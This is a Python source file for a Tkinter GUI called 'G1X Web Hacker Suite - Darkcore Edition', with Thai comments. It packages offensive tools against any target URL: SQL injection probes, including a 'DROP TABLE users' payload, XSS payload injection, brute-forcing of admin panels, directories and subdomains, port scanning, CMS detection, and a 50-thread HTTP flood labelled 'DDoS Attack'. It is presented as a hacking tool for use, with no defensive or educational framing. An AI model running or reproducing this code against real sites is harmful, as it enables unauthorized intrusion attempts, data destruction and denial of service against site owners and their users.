#!/usr/bin/env python3
# G1X Web Hacker Suite - Darkcore Edition
# ใช้แค่ Python ล้วนๆ ไม่ต้องติดตั้งอะไรเพิ่ม

import os
import sys
import time
import json
import random
import socket
import threading
import subprocess
import urllib.request
import urllib.parse
import ssl
import re
from datetime import datetime

try:
    import tkinter as tk
    from tkinter import ttk, scrolledtext, messagebox, filedialog
except:
    print("[!] ติดตั้ง Tkinter ไม่ได้ (ควรมีอยู่แล้ว)")
    sys.exit(1)

# ============================================================
# โลโก้ใหม่ - G1X Darkcore
# ============================================================
logo = r'''
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║    ██████   █████  ██████  ██   ██  ██████  ██████  ███████ ║
║   ██       ██   ██ ██   ██ ██  ██  ██   ██ ██   ██ ██      ║
║   ██   ███ ███████ ██████  █████   ██████  ██████  █████   ║
║   ██    ██ ██   ██ ██   ██ ██  ██  ██   ██ ██   ██ ██      ║
║    ██████  ██   ██ ██   ██ ██   ██ ██   ██ ██   ██ ███████ ║
║                                                              ║
║   ██████  █████   █████  ███████ ██   ██ ██    ██ ███████  ║
║   ██   ██ ██   ██ ██   ██ ██      ██ ██  ██    ██ ██       ║
║   ██████  ███████ ███████ █████    ███   ██    ██ █████    ║
║   ██   ██ ██   ██ ██   ██ ██      ██ ██  ██    ██ ██       ║
║   ██   ██ ██   ██ ██   ██ ███████ ██   ██  ██████  ███████ ║
║                                                              ║
║              ⚡ DARKCORE ULTIMATE EDITION ⚡                ║
╚══════════════════════════════════════════════════════════════╝
'''

class WebHacker:
    def __init__(self, log_callback=None):
        self.log_callback = log_callback
        self.running = True
        
    def log(self, msg):
        if self.log_callback:
            self.log_callback(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")
        else:
            print(msg)
    
    def request_get(self, url, timeout=5):
        try:
            ctx = ssl._create_unverified_context()
            req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'})
            with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
                return resp.read().decode('utf-8', errors='ignore')
        except:
            return None
    
    def sql_injection(self, target):
        self.log("🔍 เริ่ม SQL Injection Scan...")
        payloads = ["'", "\"", "' OR '1'='1", "'; DROP TABLE users; --", "' UNION SELECT NULL--"]
        found = []
        for payload in payloads:
            if not self.running:
                break
            url = target + payload
            try:
                data = self.request_get(url)
                if data and ("sql" in data.lower() or "mysql" in data.lower() or "syntax" in data.lower()):
                    found.append(url)
                    self.log(f"✅ พบ SQL Injection: {url}")
            except:
                pass
            time.sleep(0.1)
        if not found:
            self.log("❌ ไม่พบ SQL Injection")
        return found
    
    def xss_scanner(self, target):
        self.log("🔍 เริ่ม XSS Scan...")
        payloads = ["<script>alert('XSS')</script>", "<img src=x onerror=alert(1)>", "javascript:alert('XSS')"]
        found = []
        for payload in payloads:
            if not self.running:
                break
            url = target + "?q=" + urllib.parse.quote(payload)
            try:
                data = self.request_get(url)
                if data and payload in data:
                    found.append(url)
                    self.log(f"✅ พบ XSS: {url}")
            except:
                pass
            time.sleep(0.1)
        if not found:
            self.log("❌ ไม่พบ XSS")
        return found
    
    def admin_finder(self, target):
        self.log("🔍 กำลังค้นหา Admin Panel...")
        admins = ['admin', 'administrator', 'login', 'wp-admin', 'admin/login', 'admin/index', 'cpanel', 'admincp', 'panel', 'dashboard']
        found = []
        for admin in admins:
            if not self.running:
                break
            url = target + '/' + admin
            try:
                data = self.request_get(url)
                if data:
                    found.append(url)
                    self.log(f"✅ พบ: {url}")
            except:
                pass
            time.sleep(0.1)
        if not found:
            self.log("❌ ไม่พบ Admin Panel")
        return found
    
    def port_scanner(self, target):
        self.log("🔍 กำลังสแกนพอร์ต...")
        host = urllib.parse.urlparse(target).netloc or target
        common_ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995, 1723, 3306, 3389, 5900, 8080, 8443]
        open_ports = []
        for port in common_ports:
            if not self.running:
                break
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                result = sock.connect_ex((host, port))
                if result == 0:
                    open_ports.append(str(port))
                    self.log(f"✅ พอร์ต {port} เปิด")
                sock.close()
            except:
                pass
        if not open_ports:
            self.log("❌ ไม่พบพอร์ตที่เปิด")
        return open_ports
    
    def subdomain_scanner(self, target):
        self.log("🔍 กำลังค้นหา Subdomain...")
        host = urllib.parse.urlparse(target).netloc
        subdomains = ['www', 'mail', 'ftp', 'admin', 'dev', 'test', 'stage', 'api', 'app', 'blog', 'shop', 'forum', 'wiki', 'cpanel', 'webmail']
        found = []
        for sub in subdomains:
            if not self.running:
                break
            url = f"https://{sub}.{host}"
            try:
                data = self.request_get(url)
                if data:
                    found.append(url)
                    self.log(f"✅ พบ: {url}")
            except:
                pass
            time.sleep(0.1)
        if not found:
            self.log("❌ ไม่พบ Subdomain")
        return found
    
    def dir_scanner(self, target):
        self.log("🔍 กำลังสแกน Directory...")
        dirs = ['backup', 'admin', 'images', 'css', 'js', 'uploads', 'tmp', 'logs', 'config', 'database', 'sql', 'private', 'assets', 'static']
        found = []
        for d in dirs:
            if not self.running:
                break
            url = target + '/' + d
            try:
                data = self.request_get(url)
                if data:
                    found.append(url)
                    self.log(f"✅ พบ: {url}")
            except:
                pass
            time.sleep(0.1)
        if not found:
            self.log("❌ ไม่พบ Directory")
        return found
    
    def ddos_attack(self, target, threads=50):
        self.log(f"🔥 เริ่ม DDoS Attack: {target} (Threads: {threads})")
        count = 0
        stop_flag = False
        
        def attack():
            nonlocal count, stop_flag
            while not stop_flag and self.running:
                try:
                    self.request_get(target, timeout=1)
                    count += 1
                except:
                    pass
                time.sleep(0.01)
        
        threads_list = []
        for i in range(threads):
            t = threading.Thread(target=attack)
            t.daemon = True
            t.start()
            threads_list.append(t)
        
        while self.running:
            self.log(f"🔥 แพ็กเก็ตที่ส่ง: {count}")
            time.sleep(3)
        
        stop_flag = True
        for t in threads_list:
            t.join(timeout=0.1)
        
        self.log(f"🛑 หยุดโจมตี รวม: {count} แพ็กเก็ต")
        return count
    
    def whois_lookup(self, target):
        self.log("🔍 กำลัง Whois Lookup...")
        host = urllib.parse.urlparse(target).netloc
        try:
            result = subprocess.check_output(['whois', host], stderr=subprocess.DEVNULL, text=True, timeout=10)
            self.log("✅ Whois สำเร็จ")
            return result[:5000]
        except:
            self.log("❌ Whois ไม่ทำงาน")
            return None
    
    def cms_detect(self, target):
        self.log("🔍 กำลังตรวจจับ CMS...")
        indicators = {
            'WordPress': ['wp-content', 'wp-admin', 'wp-includes'],
            'Joomla': ['administrator', 'components', 'modules'],
            'Drupal': ['sites', 'modules', 'themes'],
            'Magento': ['skin', 'app', 'media'],
        }
        found = []
        for cms, inds in indicators.items():
            for ind in inds:
                url = target + '/' + ind
                try:
                    data = self.request_get(url)
                    if data:
                        found.append(cms)
                        self.log(f"✅ พบ CMS: {cms}")
                        break
                except:
                    pass
        if not found:
            self.log("❌ ไม่พบ CMS")
        return list(set(found))

class G1XWebHackerGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("G1X Web Hacker Suite - Darkcore")
        self.root.geometry("1100x750")
        self.root.configure(bg='#0a0e17')
        self.root.resizable(True, True)
        
        self.hacker = WebHacker(self.log)
        self.thread = None
        self.running = False
        
        self.create_widgets()
        
    def create_widgets(self):
        style = ttk.Style()
        style.theme_use('clam')
        style.configure('Dark.TFrame', background='#0a0e17')
        style.configure('Dark.TLabel', background='#0a0e17', foreground='#aaccee')
        
        main_frame = ttk.Frame(self.root, style='Dark.TFrame')
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Header - โลโก้ใหม่
        header = tk.Label(main_frame, text=logo, font=('Courier', 9), fg='#00ccff', bg='#0a0e17', justify=tk.LEFT)
        header.pack()
        
        # Target
        target_frame = ttk.Frame(main_frame, style='Dark.TFrame')
        target_frame.pack(fill=tk.X, pady=5)
        
        tk.Label(target_frame, text="🎯 Target:", fg='#aaccee', bg='#0a0e17', font=('Arial', 12)).pack(side=tk.LEFT, padx=5)
        self.target_entry = tk.Entry(target_frame, bg='#0a111f', fg='#c8d6e5', insertbackground='white', font=('Arial', 12))
        self.target_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=5)
        self.target_entry.insert(0, "http://example.com")
        
        # Buttons
        btn_frame = ttk.Frame(main_frame, style='Dark.TFrame')
        btn_frame.pack(fill=tk.X, pady=5)
        
        self.scan_btn = tk.Button(btn_frame, text="🚀 Start Scan", bg='#0f2a1a', fg='#66ff88', font=('Arial', 11), 
                                  command=self.start_scan, padx=20)
        self.scan_btn.pack(side=tk.LEFT, padx=5)
        
        self.stop_btn = tk.Button(btn_frame, text="🛑 Stop", bg='#3a0f0f', fg='#ff6666', font=('Arial', 11),
                                  command=self.stop_scan, padx=20, state=tk.DISABLED)
        self.stop_btn.pack(side=tk.LEFT, padx=5)
        
        # Notebook (Tabs)
        self.notebook = ttk.Notebook(main_frame)
        self.notebook.pack(fill=tk.BOTH, expand=True, pady=10)
        
        # Tools Tab
        tools_frame = ttk.Frame(self.notebook, style='Dark.TFrame')
        self.notebook.add(tools_frame, text="🔧 Tools")
        self.create_tools_tab(tools_frame)
        
        # Results Tab
        results_frame = ttk.Frame(self.notebook, style='Dark.TFrame')
        self.notebook.add(results_frame, text="📊 Results")
        self.create_results_tab(results_frame)
        
        # Log Tab
        log_frame = ttk.Frame(self.notebook, style='Dark.TFrame')
        self.notebook.add(log_frame, text="📋 Log")
        self.create_log_tab(log_frame)
        
    def create_tools_tab(self, parent):
        tools = [
            ("💉 SQL Injection", self.run_sqli),
            ("🧪 XSS Scanner", self.run_xss),
            ("🔑 Admin Panel Finder", self.run_admin),
            ("🔌 Port Scanner", self.run_port),
            ("🌐 Subdomain Scanner", self.run_subdomain),
            ("📁 Directory Scanner", self.run_dir),
            ("🔥 DDoS Attack", self.run_ddos),
            ("🔍 Whois Lookup", self.run_whois),
            ("📦 CMS Detector", self.run_cms),
        ]
        
        row, col = 0, 0
        for name, cmd in tools:
            frame = tk.LabelFrame(parent, text=name, bg='#0d1422', fg='#00ccff', font=('Arial', 10))
            frame.grid(row=row, column=col, padx=5, pady=5, sticky='nsew')
            
            btn = tk.Button(frame, text=f"▶ Run", bg='#0f1f3a', fg='#aaccee', 
                           command=cmd, font=('Arial', 10), padx=10)
            btn.pack(padx=10, pady=10)
            
            col += 1
            if col > 2:
                col = 0
                row += 1
        
        for i in range(row+1):
            parent.grid_rowconfigure(i, weight=1)
        for i in range(3):
            parent.grid_columnconfigure(i, weight=1)
    
    def create_results_tab(self, parent):
        self.result_text = scrolledtext.ScrolledText(parent, bg='#0a111f', fg='#c8d6e5', 
                                                     insertbackground='white', font=('Consolas', 11))
        self.result_text.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        btn_frame = ttk.Frame(parent, style='Dark.TFrame')
        btn_frame.pack(fill=tk.X)
        
        clear_btn = tk.Button(btn_frame, text="🗑 Clear Results", bg='#1a1a2a', fg='#ff6666',
                              command=lambda: self.result_text.delete(1.0, tk.END), font=('Arial', 10))
        clear_btn.pack(side=tk.RIGHT, padx=5, pady=5)
    
    def create_log_tab(self, parent):
        self.log_text = scrolledtext.ScrolledText(parent, bg='#0a111f', fg='#c8d6e5',
                                                  insertbackground='white', font=('Consolas', 10))
        self.log_text.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        btn_frame = ttk.Frame(parent, style='Dark.TFrame')
        btn_frame.pack(fill=tk.X)
        
        clear_btn = tk.Button(btn_frame, text="🗑 Clear Log", bg='#1a1a2a', fg='#ff6666',
                              command=lambda: self.log_text.delete(1.0, tk.END), font=('Arial', 10))
        clear_btn.pack(side=tk.RIGHT, padx=5, pady=5)
    
    def log(self, msg):
        self.log_text.insert(tk.END, msg + "\n")
        self.log_text.see(tk.END)
    
    def result(self, msg):
        self.result_text.insert(tk.END, msg + "\n")
        self.result_text.see(tk.END)
    
    def get_target(self):
        target = self.target_entry.get().strip()
        if not target:
            messagebox.showwarning("Warning", "Please enter a target URL!")
            return None
        if not target.startswith(('http://', 'https://')):
            target = 'http://' + target
        return target
    
    def start_scan(self):
        self.running = True
        self.scan_btn.config(state=tk.DISABLED)
        self.stop_btn.config(state=tk.NORMAL)
        self.hacker.running = True
    
    def stop_scan(self):
        self.running = False
        self.hacker.running = False
        self.scan_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        self.log("🛑 Scan stopped by user")
    
    def scan_finished(self):
        self.scan_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        self.log("✅ Scan finished!")
    
    def run_scan(self, func):
        target = self.get_target()
        if not target:
            self.scan_btn.config(state=tk.NORMAL)
            self.stop_btn.config(state=tk.DISABLED)
            return
        
        self.result_text.delete(1.0, tk.END)
        self.start_scan()
        
        def task():
            try:
                result = func(target)
                self.root.after(0, lambda: self.display_result(result))
            except Exception as e:
                self.root.after(0, lambda: self.log(f"❌ Error: {e}"))
            finally:
                self.root.after(0, self.scan_finished)
        
        self.thread = threading.Thread(target=task)
        self.thread.daemon = True
        self.thread.start()
    
    def display_result(self, result):
        if result:
            self.result("="*50)
            self.result(f"📊 ผลลัพธ์: {len(result)} รายการ")
            for item in result:
                self.result(f"  • {item}")
            self.result("="*50)
        else:
            self.result("❌ ไม่พบผลลัพธ์")
    
    def run_sqli(self):
        self.run_scan(self.hacker.sql_injection)
    
    def run_xss(self):
        self.run_scan(self.hacker.xss_scanner)
    
    def run_admin(self):
        self.run_scan(self.hacker.admin_finder)
    
    def run_port(self):
        self.run_scan(self.hacker.port_scanner)
    
    def run_subdomain(self):
        self.run_scan(self.hacker.subdomain_scanner)
    
    def run_dir(self):
        self.run_scan(self.hacker.dir_scanner)
    
    def run_cms(self):
        self.run_scan(self.hacker.cms_detect)
    
    def run_whois(self):
        target = self.get_target()
        if not target:
            return
        
        self.result_text.delete(1.0, tk.END)
        self.start_scan()
        
        def task():
            try:
                result = self.hacker.whois_lookup(target)
                self.root.after(0, lambda: self.display_whois(result))
            except Exception as e:
                self.root.after(0, lambda: self.log(f"❌ Error: {e}"))
            finally:
                self.root.after(0, self.scan_finished)
        
        self.thread = threading.Thread(target=task)
        self.thread.daemon = True
        self.thread.start()
    
    def display_whois(self, result):
        if result:
            self.result("="*50)
            self.result("📊 Whois Result:")
            self.result(result)
            self.result("="*50)
        else:
            self.result("❌ ไม่พบข้อมูล")
    
    def run_ddos(self):
        target = self.get_target()
        if not target:
            return
        
        self.result_text.delete(1.0, tk.END)
        self.start_scan()
        
        def task():
            try:
                self.hacker.ddos_attack(target, threads=50)
            except Exception as e:
                self.root.after(0, lambda: self.log(f"❌ Error: {e}"))
            finally:
                self.root.after(0, self.scan_finished)
        
        self.thread = threading.Thread(target=task)
        self.thread.daemon = True
        self.thread.start()

def main():
    root = tk.Tk()
    app = G1XWebHackerGUI(root)
    root.mainloop()

if __name__ == "__main__":
    main()